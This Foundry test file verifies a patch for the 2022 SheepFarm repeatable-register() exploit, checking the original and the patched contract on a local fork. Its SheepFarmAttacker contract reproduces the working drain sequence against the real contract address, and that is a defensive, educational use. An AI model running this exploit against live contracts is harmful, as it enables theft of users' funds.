// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the SheepFarm (Nov 2022) repeatable-register() free-gem mint.
//
// The fix (patch/fix.diff): register() writes villages[user].timestamp = block.timestamp,
// the field its own "just new users" guard reads, so the referral bonus can only be
// collected once per address. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/SheepFarm.sol) compiled with the on-chain contract's exact
// compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-11-SheepFarm_exp --match-path test/SheepFarm_patch.sol -vv

interface ISheepFarm {
    function register(address neighbor) external;
    function addGems() external payable;
    function upgradeVillage(uint256 farmId) external;
    function withdrawMoney(uint256 wool) external;
    function sellVillage() external;
    function collectMoney() external;
    // The public getter returns 14 fields; only the first five are decoded here
    // (gems, money, money2, yield, timestamp), the rest of the return data is ignored.
    function villages(address user)
        external
        view
        returns (uint256 gems, uint256 money, uint256 money2, uint256 yield, uint256 timestamp);
}

ISheepFarm constant SHEEP_FARM = ISheepFarm(0x4726010da871f4b57b5031E3EA48Bde961F122aA);
address constant NEIGHBOR = 0x14598f3a9f3042097486DC58C65780Daf3e3acFB;

/// The DeFiHackLabs attack from test/SheepFarm_exp.sol (same calls, same order), moved
/// into its own contract so it can run against both versions.
contract SheepFarmAttacker {
    function run() external payable {
        for (uint8 i = 0; i < 200; i++) {
            SHEEP_FARM.register(NEIGHBOR);
        }
        SHEEP_FARM.addGems{value: 5 * 1e14}();
        for (uint8 i = 0; i < 3; i++) {
            SHEEP_FARM.upgradeVillage(i);
        }
        SHEEP_FARM.sellVillage();
        SHEEP_FARM.withdrawMoney(20_000);
    }

    receive() external payable {}
}

contract SheepFarmPatchTest is Test {
    uint256 constant DEPOSIT = 5 * 1e14; // the attack's token addGems deposit (0.0005 BNB)
    string constant PATCHED_RUNTIME = "patch/runtime/0x4726010da871f4b57b5031e3ea48bde961f122aa.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 23_088_156);
        vm.label(address(SHEEP_FARM), "SheepFarm");
        vm.label(NEIGHBOR, "Neighbor");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(SHEEP_FARM), code);
    }

    function _gems(address user) internal view returns (uint256 gems) {
        (gems,,,,) = SHEEP_FARM.villages(user);
    }

    function _money(address user) internal view returns (uint256 money) {
        (, money,,,) = SHEEP_FARM.villages(user);
    }

    function _timestamp(address user) internal view returns (uint256 ts) {
        (,,,, ts) = SHEEP_FARM.villages(user);
    }

    /// Control: on the original code the attack turns 0.0005 BNB into a 0.098 BNB payout.
    function test_vulnerable_freeGemsCashedOut() public {
        SheepFarmAttacker attacker = new SheepFarmAttacker();
        uint256 farmBefore = address(SHEEP_FARM).balance;
        attacker.run{value: DEPOSIT}();
        emit log_named_decimal_uint("vulnerable: attacker BNB after", address(attacker).balance, 18);
        emit log_named_decimal_uint("vulnerable: SheepFarm lost", farmBefore - address(SHEEP_FARM).balance, 18);
        emit log_named_uint("vulnerable: attacker gems left", _gems(address(attacker)));
        assertEq(address(attacker).balance, 0.098 ether, "attacker is paid 0.098 BNB");
        assertGt(farmBefore - address(SHEEP_FARM).balance, 0.09 ether, "SheepFarm pays out the pool");
    }

    /// Patched: the same attack reverts on the second register(); nothing is minted or paid.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        SheepFarmAttacker attacker = new SheepFarmAttacker();
        uint256 farmBefore = address(SHEEP_FARM).balance;
        vm.deal(address(this), DEPOSIT);

        vm.expectRevert(bytes("just new users"));
        attacker.run{value: DEPOSIT}();

        emit log_named_decimal_uint("patched: SheepFarm balance before", farmBefore, 18);
        emit log_named_decimal_uint("patched: SheepFarm balance after", address(SHEEP_FARM).balance, 18);
        assertEq(address(SHEEP_FARM).balance, farmBefore, "SheepFarm keeps its BNB");
        assertEq(address(attacker).balance, 0, "attacker gets nothing");
        assertEq(_gems(address(attacker)), 0, "no free gems booked");

        // Step by step, the same calls from the attacker's address: the first register()
        // pays the one-time bonus, every repeat reverts, and the cash-out has nothing to pay.
        vm.deal(address(attacker), DEPOSIT);
        vm.startPrank(address(attacker));
        SHEEP_FARM.register(NEIGHBOR);
        assertEq(_gems(address(attacker)), 20, "one bonus: 20 gems");
        for (uint8 i = 0; i < 199; i++) {
            vm.expectRevert(bytes("just new users"));
            SHEEP_FARM.register(NEIGHBOR);
        }
        SHEEP_FARM.addGems{value: DEPOSIT}();
        assertEq(_gems(address(attacker)), 21, "20 bonus + 1 bought");
        vm.expectRevert(); // 21 - 40 gems underflows (panic 0x11)
        SHEEP_FARM.upgradeVillage(0);
        vm.expectRevert(bytes("Only first farm is available"));
        SHEEP_FARM.upgradeVillage(1);
        vm.expectRevert(bytes("Only first farm is available"));
        SHEEP_FARM.upgradeVillage(2);
        SHEEP_FARM.sellVillage();
        assertEq(_money(address(attacker)), 0, "no yield, no wool");
        vm.expectRevert();
        SHEEP_FARM.withdrawMoney(20_000);
        vm.stopPrank();

        uint256 feeToOwners = (DEPOSIT * 5) / 100; // addGems' 5% ether fee leaves the contract
        assertEq(address(SHEEP_FARM).balance, farmBefore + DEPOSIT - feeToOwners, "only the deposit moved");
        assertEq(address(attacker).balance, 0, "attacker is down its 0.0005 BNB deposit");
    }

    /// The patch keeps the game working: register once, buy gems, upgrade, earn wool, withdraw.
    /// The registration timestamp does not inflate yield (syncVillage re-anchors it).
    function test_patched_honestPlayerStillEarnsAndWithdraws() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        uint256 neighborGemsBefore = _gems(NEIGHBOR);

        vm.startPrank(alice);
        SHEEP_FARM.register(NEIGHBOR);
        assertEq(_gems(alice), 20, "referral bonus credited once");
        assertEq(_timestamp(alice), block.timestamp, "registration recorded");
        vm.expectRevert(bytes("just new users"));
        SHEEP_FARM.register(NEIGHBOR);

        vm.warp(block.timestamp + 5 hours); // waiting before the first deposit earns nothing
        SHEEP_FARM.addGems{value: 0.05 ether}(); // 100 gems
        assertEq(_gems(alice), 120, "20 bonus + 100 bought");
        assertEq(_gems(NEIGHBOR), neighborGemsBefore + 8, "neighbor gets its 8% referral gems");

        SHEEP_FARM.upgradeVillage(0); // 40 gems, yield 5/hr
        assertEq(_gems(alice), 80, "upgrade paid with gems");

        vm.warp(block.timestamp + 10 hours);
        SHEEP_FARM.collectMoney();
        assertEq(_money(alice), 50, "10 hours x 5 wool, nothing for the time before the upgrade");

        uint256 before = alice.balance;
        SHEEP_FARM.withdrawMoney(50);
        vm.stopPrank();
        assertEq(alice.balance - before, (50 * 5e12 * 98) / 100, "wool paid out minus the 2% fee");
        emit log_named_uint("patched: alice wool after 10h", 50);
        emit log_named_decimal_uint("patched: alice withdrew", alice.balance - before, 18);
    }
}
